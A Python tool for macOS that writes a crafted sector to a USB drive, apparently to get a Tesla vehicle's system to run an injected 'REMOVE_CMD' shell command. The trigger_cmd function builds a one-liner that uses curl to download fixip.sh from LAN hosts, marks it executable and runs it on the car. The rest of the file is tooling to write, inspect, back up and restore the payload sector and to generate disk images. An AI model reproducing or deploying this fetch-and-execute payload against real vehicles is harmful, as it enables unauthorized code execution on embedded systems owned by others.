#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Create/maintain the Tesla REMOVE_CMD trigger USB drive (macOS).

Stock behavior: only write the USB drive's "second-to-last sector" (512 bytes), keeping other files on the drive;
back up the original sector before writing, read back to verify after writing, and auto-restore on failure. Also "sector inspect / restore original sector".

Subcommands (called by the SwiftUI app, JSON output):
  --info                 list external physical disks (model/capacity/total sectors/target LBA)
  --inspect DEV          read-only inspect DEV's N-2 sector (whether it contains a trigger command, hex, decoded command)
  --restore DEV [--bak F] write the backed-up original sector back to DEV (latest by default)
  --device DEV --ips "..." [--yes]  write only the last 512 bytes (needs root)
  --image/--size-mb/--hex  legacy whole-disk image creation path (for testing)
"""
import argparse
import subprocess
import sys
import os
import json
import glob
import time

import usbdisk
from netinfo import pc_ips


def trigger_cmd(ips):
    return ("/bin/sh -c 'for H in %s; do "
            "curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; "
            "done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'"
            % ' '.join(ips))


def list_disks():
    out = subprocess.run(['diskutil', 'list', 'external', 'physical'],
                         capture_output=True, text=True).stdout
    nodes = []
    for line in out.splitlines():
        if '/dev/disk' in line:
            tok = line[line.index('/dev/disk'):].split()[0]
            if tok not in nodes:
                nodes.append(tok)
    res = []
    for n in nodes:
        try:
            info = usbdisk.disk_info(n)
            bps = info['bps'] or 512
            _, _, lba = usbdisk._payload_offset(info['total_bytes'], bps)
            res.append(dict(device=info['node'], model=info['model'],
                            sectors=info['sectors'],
                            size_gb=round(info['total_bytes'] / 1e9, 1),
                            bps=bps, lba=lba))
        except Exception as e:
            res.append(dict(device=n, error=str(e)))
    return res


def inspect(dev, lba=None):
    data, info, real_lba = usbdisk.read_payload(dev)
    if lba is None:
        lba = real_lba
    has_cmd = b'E:REMOVE_CMD=' in data
    cmd = ''
    if has_cmd:
        cmd = data.split(b'E:REMOVE_CMD=', 1)[1].split(b'\n', 1)[0].decode('utf-8', 'replace')
    empty = all(b == 0 for b in data)
    return dict(device=info['node'], model=info['model'], lba=lba,
                total_sectors=info['sectors'], bps=info['bps'],
                has_cmd=has_cmd, empty=empty,
                cmd=cmd, hex=' '.join('%02x' % b for b in data[:128]))


def find_backup(dev):
    node = usbdisk.disk_info(dev)['node'].split('/')[-1]
    files = sorted(glob.glob(os.path.join(usbdisk.backup_root(), node + '_LBA*.bak')))
    return files[-1] if files else None


def restore(dev, bak=None):
    path = bak or find_backup(dev)
    if not path or not os.path.exists(path):
        return dict(ok=False, msg='no sector backup found for this disk')
    data = open(path, 'rb').read()
    try:
        lba = usbdisk.restore_sector(dev, data)
        return dict(ok=True, lba=lba, backup=path)
    except PermissionError as e:
        return dict(ok=False, msg='disk write rejected by the kernel: %s' % (str(e) or 'insufficient permission'))
    except Exception as e:
        return dict(ok=False, msg=str(e))


def diagnose(dev):
    """Disk-write feasibility diagnostics: device attributes, mount state, whether both write paths can be opened."""
    try:
        return dict(ok=True, **usbdisk.diagnose(dev))
    except Exception as e:
        return dict(ok=False, msg=str(e))


def _write_diag_log(dev, exc):
    """Write the full diagnostics to a log, so key fields are not lost when the GUI truncates.
    Written in the same directory as the script, reachable by both root and normal users, easy to tail."""
    try:
        d = diagnose(dev)
        d['error'] = str(exc)
        p = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                         'usb_diag_%s_%s.log'
                         % (str(dev).split('/')[-1], time.strftime('%Y%m%d_%H%M%S')))
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(d, f, ensure_ascii=False, indent=2)
        return p
    except Exception:
        return ''


def make_tail(dev, ips, yes):
    if not yes:
        return dict(ok=False, msg='--yes confirmation required')
    if not ips:
        return dict(ok=False, msg='no candidate IP')
    try:
        r = usbdisk.write_tail(dev, trigger_cmd(ips).encode())
        return dict(ok=True, lba=r['lba'], backup=r['backup'],
                    model=r['info']['model'], sectors=r['info']['sectors'],
                    unmounted=r.get('unmounted') or [])
    except PermissionError as e:
        log = _write_diag_log(dev, e)
        return dict(ok=False, msg=str(e) or 'insufficient permission',
                    diag_log=log, euid=os.geteuid())
    except Exception as e:
        return dict(ok=False, msg=str(e))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--info', action='store_true')
    ap.add_argument('--inspect', metavar='DEV')
    ap.add_argument('--diag', metavar='DEV')
    ap.add_argument('--restore', metavar='DEV')
    ap.add_argument('--bak')
    ap.add_argument('--device', metavar='DEV')
    ap.add_argument('--ips', default=None)
    ap.add_argument('--yes', action='store_true')
    ap.add_argument('--image', metavar='IMG')
    ap.add_argument('--size-mb', type=int, default=64)
    ap.add_argument('--hex', action='store_true')
    ap.add_argument('--lba', type=int, default=None)
    a = ap.parse_args()

    if a.info:
        print(json.dumps(list_disks(), ensure_ascii=False)); return
    if a.inspect:
        print(json.dumps(inspect(a.inspect, a.lba), ensure_ascii=False)); return
    if a.diag:
        print(json.dumps(diagnose(a.diag), ensure_ascii=False)); return
    if a.restore:
        print(json.dumps(restore(a.restore, a.bak), ensure_ascii=False)); return
    if a.device:
        ips = a.ips.split() if a.ips else pc_ips()
        print(json.dumps(make_tail(a.device, ips, a.yes), ensure_ascii=False)); return

    # Legacy image-creation path (testing/offline)
    ips = a.ips.split() if a.ips else pc_ips()
    if not ips:
        sys.exit('[!] no LAN IP found')
    sec = usbdisk.build_payload_sector(trigger_cmd(ips).encode())
    if a.hex:
        usbdisk.dump_hex(sec); return
    img = a.image or 'tesla_trigger.img'
    usbdisk.make_image(img, a.size_mb, sec, b'TESLACAM')
    print('[+] image generated: %s' % img)


if __name__ == '__main__':
    main()
